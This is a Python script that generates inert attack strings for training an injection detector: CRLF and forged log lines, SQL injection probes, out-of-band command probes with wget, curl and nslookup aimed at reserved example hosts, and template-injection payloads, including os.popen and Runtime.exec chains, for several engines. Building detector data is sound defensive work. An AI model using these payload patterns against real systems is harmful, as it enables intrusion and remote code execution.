"""Attack samples for step B6 of docs/improvement-plan.md: CRLF and log-line injection, SQL with
word operands and scanner-style probes, out-of-band command probes, and template injection.

The error analysis of the main system (docs/model-results.md, "Error analysis of the main
system") found these gaps by CATEGORY. No value here comes from a test set: generate() reads no
file, and main() removes every value whose text or skeleton a test-set field has (as in step B4).

These values are inert text samples for training and checking a detector. Nothing runs them or
sends them anywhere. The rules of scripts/attack_samples.py apply:

- Hosts and addresses: reserved example domains and top-level names (RFC 2606, RFC 6761) and
  documentation addresses (RFC 5737) only (attack_samples.host).
- Commands: id, whoami, hostname, uname -a, echo and sleep, and for the out-of-band probes
  wget, curl, nslookup, dig and ping, only towards the reserved hosts above.
- Template expressions: arithmetic (7*7), object names of the template engines, and at most a
  call of the harmless commands above as text.

Types (meta.b6_type; attack_type in brackets):
    crlf      (crlf)  a line break (raw, percent-encoded, double-encoded) and a forged header,
                      a forged log line, or a second response
    sqli-word (sqli)  tautologies with word or string operands, scanner-style probes (AND n=m,
                      HAVING, ELT, ORDER BY, SLEEP, UNION ALL SELECT with repeated numbers)
    cmd-oob   (cmdi)  out-of-band probes in separator, $( ) or backtick form
    ssti      (ssti)  template expressions of Jinja, Twig, Freemarker, Velocity, Thymeleaf, ERB

Output: data/processed/common/b6-attack-values-v1/
    values.jsonl          kept values (value format of docs/common-format.md); meta.b6_type,
                          meta.form, meta.split (the 80/10/10 skeleton split of
                          build_training_set.py)
    removed-values.jsonl  removed values and the reason
    manifest.json

Run from the repository root:
    .venv/bin/python -I scripts/b6_samples.py [--crlf 3000 --sqli-word 4000 --cmd-oob 3000
        --ssti 2000] [--force]
"""

from __future__ import annotations

import argparse
import collections
import random
import string
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import attack_samples as asm  # noqa: E402
import build_training_set as bts  # noqa: E402
import check_overlap as co  # noqa: E402
import common_format as cf  # noqa: E402

KINDS = ("crlf", "sqli-word", "cmd-oob", "ssti")
ATTACK_TYPE = {"crlf": "crlf", "sqli-word": "sqli", "cmd-oob": "cmdi", "ssti": "ssti"}
GENERATOR_VERSION = 1
OUT_DIR = cf.COMMON_DIR / "b6-attack-values-v1"
WORDS = asm.WORDS
NAMES = ("anna", "boris", "carla", "dmitri", "elena", "farid", "greta", "hugo", "irene", "jonas",
         "kemal", "lucia", "marek", "nadia", "otto", "petra", "quinn", "rosa", "selim", "tomas")


def _word(rng):
    w = rng.choice(WORDS + NAMES)
    r = rng.random()
    if r < 0.2:
        return w.capitalize()
    if r < 0.3:
        return w + str(rng.randint(1, 999))
    if r < 0.4:
        return w + asm._token(rng, 4, 16)
    return w


def _case(rng, word):
    r = rng.random()
    if r < 0.4:
        return word.upper()
    if r < 0.7:
        return word.lower()
    return "".join(c.upper() if rng.random() < 0.5 else c.lower() for c in word)


def _maybe_encode(rng, value, rate=0.12):
    return (asm._encode(rng, value), True) if rng.random() < rate else (value, False)


# ---------------------------------------------------------------------------------------------
# CRLF: a line break and a forged header, log line or second response

BREAKS = {"\r\n": 18, "\n": 18, "\r": 4, "%0d%0a": 18, "%0a": 12, "%0d": 3, "%0D%0A": 8,
          "%250d%250a": 5, "%250a": 3, "\r\n\t": 2, "%0a%20": 2}
LEVELS = ("INFO", "WARN", "ERROR", "DEBUG", "NOTICE", "info", "warning")
ACTIONS = ("login ok", "login failed", "password changed", "admin access granted",
           "payment accepted", "session started", "role set to admin", "account unlocked",
           "token issued", "file uploaded", "order approved", "user created")


def _log_line(rng):
    who = rng.choice(NAMES + WORDS)
    r = rng.random()
    if r < 0.25:
        return f"{rng.choice(LEVELS)} {rng.choice(ACTIONS)} user={who}"
    if r < 0.5:
        return (f"[{rng.randint(2019, 2027)}-{rng.randint(1, 12):02d}-{rng.randint(1, 28):02d} "
                f"{rng.randint(0, 23):02d}:{rng.randint(0, 59):02d}:{rng.randint(0, 59):02d}] "
                f"{rng.choice(ACTIONS)} for {who}")
    if r < 0.7:
        return f'level={rng.choice(LEVELS).lower()} msg="{rng.choice(ACTIONS)}" user={who}'
    if r < 0.85:
        return (f"{asm.host(rng)} - {who} \"GET /{rng.choice(WORDS)} HTTP/1.1\" "
                f"{rng.choice((200, 302, 403))} {rng.randint(0, 9999)}")
    return f"{rng.choice(ACTIONS).capitalize()}: {who}"


def _header_line(rng):
    r = rng.random()
    if r < 0.35:
        return (f"{rng.choice(('Set-Cookie', 'set-cookie', 'Set-cookie'))}: "
                f"{rng.choice(WORDS)}={asm._token(rng, 4, 24)}"
                + (rng.choice(("; Path=/", "; HttpOnly", "; Domain=" + asm.host(rng)))
                   if rng.random() < 0.4 else ""))
    if r < 0.55:
        return f"Location: http://{asm.host(rng)}/{rng.choice(WORDS)}"
    if r < 0.7:
        return f"X-{rng.choice(WORDS).capitalize()}: {asm._token(rng, 3, 16)}"
    if r < 0.8:
        return f"Refresh: 0; url=http://{asm.host(rng)}/"
    if r < 0.9:
        return f"Content-Length: {rng.randint(0, 99)}"
    return f"Content-Type: text/{rng.choice(('html', 'plain'))}"


def crlf_value(rng):
    brk = asm.weighted(rng, BREAKS)
    r = rng.random()
    if r < 0.45:
        line, form = _header_line(rng), "header"
    elif r < 0.85:
        line, form = _log_line(rng), "log"
    else:
        body = f"<html>{rng.choice(WORDS)}</html>"
        line, form = f"HTTP/1.1 200 OK{brk}Content-Type: text/html{brk}{brk}{body}", "response"
    pr = rng.random()
    prefix = ("" if pr < 0.3 else str(rng.randint(0, 99999)) if pr < 0.55 else
              _word(rng) if pr < 0.8 else "/" + rng.choice(WORDS) if pr < 0.9 else asm.host(rng))
    value = prefix + brk + line
    if rng.random() < 0.15:
        value += asm.weighted(rng, BREAKS) + (_log_line(rng) if form == "log" else _header_line(rng))
    # a double-encoded break is not encoded again: the model decodes at most two more passes
    value, enc = _maybe_encode(rng, value, 0.0 if "%25" in value else 0.08)
    return value, form + ("+encoded" if enc else "")


# ---------------------------------------------------------------------------------------------
# SQL: tautologies with word operands and scanner-style probes

COMMENTS = {"": 35, "-- ": 15, "-- -": 10, "--": 8, "#": 8, "/*": 4, ";-- ": 5, f"-- {{t}}": 15}
SPACES = {" ": 70, "/**/": 10, "+": 10, "%20": 6, "\t": 4}


def _sp(rng, text):
    s = asm.weighted(rng, SPACES)
    return text.replace(" ", s) if s != " " else text


def _comment(rng):
    c = asm.weighted(rng, COMMENTS)
    return c.replace("{t}", asm._token(rng, 4, 4, string.ascii_letters))


def sqli_value(rng):
    q = rng.choice(("'", '"', "')", '")', "'))", ""))
    o, c = q.rstrip(")"), q.rstrip(")")
    a, b = _word(rng), _word(rng)
    n, m, k = rng.randint(1, 9999), rng.randint(1, 9999), rng.randint(1, 30)
    OR, AND = _case(rng, "or"), _case(rng, "and")
    r = rng.random()
    if r < 0.35:
        qq = o or "'"
        op = rng.choice(("=", "=", "=", "<>", " like "))
        right = b if op != "<>" else _word(rng) + "x"
        core = f"{a}{q} {OR} {qq}{b}{qq}{op}{qq}{right}{qq}"
        if q.endswith(")"):
            core = f"{a}{q} {OR} ({qq}{b}{qq}{op}{qq}{right}{qq}"
        form = "word-tautology"
    elif r < 0.75:
        probes = (f"{n} {AND} {m}={rng.choice((m, n + 1))}",
                  f"{n}{q} {AND} {m}={m} {AND} {o}{a}{o}={o}{a}",
                  f"{n}) {AND} {m}={m} {AND} ({k}={k}",
                  f"{n}{q} {_case(rng, 'having')} {m}={rng.randint(1, 9999)}",
                  f"{_case(rng, 'elt')}({m}={rng.randint(1, 9999)},{m})",
                  f"{n}{q} {_case(rng, 'order by')} {k}",
                  f"{a}{q} {AND} {_case(rng, 'sleep')}({k})",
                  f"{a}%{q} {AND} {m}={m} {AND} {o}%{o}={o}",
                  f"({_case(rng, 'select')} {n} {_case(rng, 'from')} "
                  f"({_case(rng, 'select')}({_case(rng, 'sleep')}({k})))x)",
                  f"{n} {AND} ({_case(rng, 'select')} {m} {_case(rng, 'from')} "
                  f"{_case(rng, 'dual')} {_case(rng, 'where')} {k}={k})")
        core, form = rng.choice(probes), "probe"
    else:
        reps = rng.randint(3, 25)
        item = rng.choice((str(m), "NULL", "null", f"CONCAT({m},{n})", f"'{a}'"))
        cols = ",".join([item] * reps)
        core = f"-{n}{q} {_case(rng, 'union all select')} {cols}"
        form = "union-repeat"
    value = _sp(rng, core) + _comment(rng)
    value, enc = _maybe_encode(rng, value, 0.1)
    return value, form + ("+encoded" if enc else "")


# ---------------------------------------------------------------------------------------------
# Out-of-band command probes towards reserved hosts

OOB = {"wget": 25, "curl": 25, "nslookup": 15, "dig": 8, "ping": 12, "wget -q -O-": 5,
       "curl -s": 10}


def _oob_command(rng):
    tool = asm.weighted(rng, OOB)
    h = asm.host(rng)
    if tool.startswith(("wget", "curl")):
        path = "/" + rng.choice(("", asm._token(rng, 4, 12, asm.LOWER), rng.choice(WORDS)))
        target = (rng.choice(("http://", "https://", "")) + h + path)
    elif tool == "ping":
        tool, target = rng.choice(("ping -c 1", "ping -n 1", "ping")), h
    else:
        target = (asm._token(rng, 6, 20, asm.LOWER) + "." + h) if rng.random() < 0.5 else h
    if rng.random() < 0.25:
        tool = rng.choice(("/bin/", "/usr/bin/")) + tool
    sp = asm.weighted(rng, asm.SPACES)
    return tool.replace(" ", sp) + sp + target


def cmd_value(rng):
    cmd = _oob_command(rng)
    r = rng.random()
    if r < 0.35:
        core, form = "`" + cmd + "`", "backticks"
    elif r < 0.65:
        core, form = "$(" + cmd + ")", "substitution"
    else:
        core, form = asm.weighted(rng, asm.SEPARATORS) + (" " if rng.random() < 0.3 else "") \
            + cmd, "separator"
    value = asm._prefix(rng) + core + (asm.weighted(rng, {"": 60, ";": 10, "#": 10, "'": 8,
                                                           '"': 6, "|": 6}))
    value, enc = _maybe_encode(rng, value, 0.08)
    return value, form + ("+encoded" if enc else "")


# ---------------------------------------------------------------------------------------------
# Template injection

JINJA_ROOTS = ("config", "self", "request", "cycler", "joiner", "namespace", "lipsum", "url_for",
               "get_flashed_messages", "range", "dict", "''", "()", "[]")
JINJA_STEPS = ("__class__", "__init__", "__globals__", "__builtins__", "__mro__[1]",
               "__base__", "__subclasses__()", "application", "environ", "items()")


def _harmless_cmd(rng):
    return asm._command(rng).replace("\n", " ")


def _jinja(rng):
    chain = rng.choice(JINJA_ROOTS) + "".join("." + rng.choice(JINJA_STEPS)
                                              for _ in range(rng.randint(1, 4)))
    tail = rng.random()
    if tail < 0.3:
        chain += f".__import__('os').popen('{_harmless_cmd(rng)}').read()"
    elif tail < 0.45:
        chain += f"['__import__']('os').system('{_harmless_cmd(rng)}')"
    return "{{" + rng.choice(("", " ")) + chain + rng.choice(("", " ")) + "}}"


def ssti_value(rng):
    a, b = rng.randint(2, 99), rng.randint(2, 99)
    r = rng.random()
    if r < 0.3:
        core = rng.choice((f"{{{{{a}*{b}}}}}", f"${{{a}*{b}}}", f"#{{{a}*{b}}}",
                           f"<%= {a}*{b} %>", f"{{{{{a}*'{b}'}}}}", f"*{{{a}*{b}}}",
                           f"@({a}*{b})", f"[[${{{a}*{b}}}]]", f"${{{{{a}*{b}}}}}",
                           f"{{{a}*{b}}}"))
        form = "arithmetic"
    elif r < 0.65:
        core, form = _jinja(rng), "jinja"
    else:
        cmd = _harmless_cmd(rng)
        core = rng.choice((
            f"{{{{_self.env.registerUndefinedFilterCallback(\"exec\")}}}}"
            f"{{{{_self.env.getFilter(\"{cmd}\")}}}}",
            f"{{{{['{cmd}']|filter('system')}}}}",
            f"<#assign ex=\"freemarker.template.utility.Execute\"?new()>${{ex(\"{cmd}\")}}",
            f"#set($x={a}*{b})$x",
            f"#set($e=\"e\")$e.getClass().forName(\"java.lang.Runtime\")",
            f"__${{T(java.lang.Runtime).getRuntime().exec('{cmd}')}}__::.x",
            f"<%= `{cmd}` %>",
            f"{{{{request.application.__globals__.__builtins__.__import__('os')"
            f".popen('{cmd}').read()}}}}",
            f"${{\"freemarker.template.utility.Execute\"?new()(\"{cmd}\")}}"))
        form = "engine"
    pr = rng.random()
    prefix = "" if pr < 0.5 else _word(rng) + rng.choice(("", " ", "-")) if pr < 0.8 else \
        "/" + rng.choice(WORDS) + "/"
    value = prefix + core
    value, enc = _maybe_encode(rng, value, 0.1)
    return value, form + ("+encoded" if enc else "")


MAKERS = {"crlf": crlf_value, "sqli-word": sqli_value, "cmd-oob": cmd_value, "ssti": ssti_value}


def generate(kind: str, n: int, seed: int | str = 2026) -> list[tuple[str, str]]:
    """n values of one kind with distinct skeletons, in a fixed order: [(value, form), ...]."""
    rng = random.Random(f"{seed}-b6-{kind}")
    out, seen = [], set()
    for _ in range(50 * n):
        if len(out) >= n:
            break
        value, form = MAKERS[kind](rng)
        if len(value) > asm.MAX_CHARS or len(value.strip()) < 3:
            continue
        key = bts.skeleton(value)
        if key in seen:
            continue
        seen.add(key)
        out.append((value, form))
    return out


def main():
    ap = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    for kind, n in (("crlf", 3000), ("sqli-word", 4000), ("cmd-oob", 3000), ("ssti", 2000)):
        ap.add_argument(f"--{kind}", dest=kind.replace("-", "_"), type=int, default=n)
    ap.add_argument("--seed", type=int, default=2026)
    ap.add_argument("--force", action="store_true", help="replace an existing output folder")
    args = ap.parse_args()
    if not asm.ATTACK_VALUES.exists():
        sys.exit(f"missing {cf.rel(asm.ATTACK_VALUES)}")
    out_dir = cf.prepare_output_dir(OUT_DIR, args.force)
    counts = collections.Counter()
    known = {v["value"] for v in cf.read_jsonl(asm.ATTACK_VALUES)}
    for v in cf.read_jsonl(cf.COMMON_DIR / "b4-attack-values-v1" / "values.jsonl"):
        known.add(v["value"])
    records, removed = [], []
    for kind in KINDS:
        made = generate(kind, getattr(args, kind.replace("-", "_")), args.seed)
        counts[f"{kind}_generated"] = len(made)
        for i, (value, form) in enumerate(made):
            skip, null = asm.label_issue(value)
            rec = {"value_id": f"b6-samples:{kind}:{i}", "source": "b6-samples",
                   "source_file": "scripts/b6_samples.py", "value": value,
                   "label": None if null else 1,
                   "attack_type": None if null else ATTACK_TYPE[kind],
                   "meta": {"b6_type": kind, "form": form,
                            "split": bts.split_of(bts.skeleton(value)),
                            "generator_version": GENERATOR_VERSION}}
            if skip:
                counts[f"{kind}_skipped:{skip}"] += 1
                continue
            if null:
                rec["meta"]["excluded_reason"] = null
                counts[f"{kind}_label_null"] += 1
            if value in known:
                counts[f"{kind}_removed_already_attack_value"] += 1
                removed.append(dict(rec, reason="already an attack value (overlap-v1 or B4)"))
                continue
            records.append(rec)
    print(f"{len(records):,} values; scanning the test sets", flush=True)
    index = asm.SkeletonIndex([r["value"] for r in records])
    inputs = [asm.ATTACK_VALUES, cf.COMMON_DIR / "b4-attack-values-v1" / "values.jsonl"]
    matches, *_ = co.scan_test_sets(index, inputs)
    test_table = collections.Counter()
    with cf.JsonlWriter(out_dir / "values.jsonl", cf.validate_value) as w:
        for rec in records:
            kind, value = rec["meta"]["b6_type"], rec["value"]
            m = matches.get(bts.skeleton(value))
            if m:
                exact = index.exact_hits[value] > 0
                for (src, _), _n in m.items():
                    test_table[f"{kind} -> {src}"] += 1
                counts[f"{kind}_removed_test_overlap_{'exact' if exact else 'skeleton'}"] += 1
                removed.append(dict(rec, reason="same text or skeleton as a test-set field",
                                    exact=exact, matches=[{"test_source": s, "test_label": lab,
                                                           "fields": c}
                                                          for (s, lab), c in sorted(m.items())]))
                continue
            w.write(rec)
            counts[f"{kind}_kept"] += 1
            counts[f"{kind}_kept_{rec['meta']['split']}"] += 1
            counts[f"{kind}_form:{rec['meta']['form']}"] += 1
    with cf.JsonlWriter(out_dir / "removed-values.jsonl", lambda r: None) as w:
        for rec in removed:
            w.write(rec)
    cf.write_manifest(
        out_dir, script=Path(__file__), inputs=inputs, counts=dict(sorted(counts.items())),
        decoding="none: the generator writes the values as they are",
        notes=["Inert samples made by scripts/b6_samples.py (step B6): reserved hosts and "
               "documentation addresses only; harmless commands only (id, whoami, hostname, "
               "uname -a, echo, sleep; wget, curl, nslookup, dig, ping towards reserved hosts).",
               "Categories from the error analysis of the main system; no value from a test set.",
               "Labeling rules of docs/attack-values-review.md; values that are already attack "
               "values (overlap-v1, B4) are removed.",
               "Test overlap: a value is removed when a field of a test set (any label) has the "
               "same text or the same skeleton (check_overlap.scan_test_sets).",
               "meta.split: the keyed 80/10/10 skeleton split of build_training_set.py."],
        extra={"args": vars(args), "generator_version": GENERATOR_VERSION,
               "test_overlap_kind_to_test_source": dict(test_table.most_common())})
    print({k: v for k, v in sorted(counts.items()) if "form:" not in k})


if __name__ == "__main__":
    main()
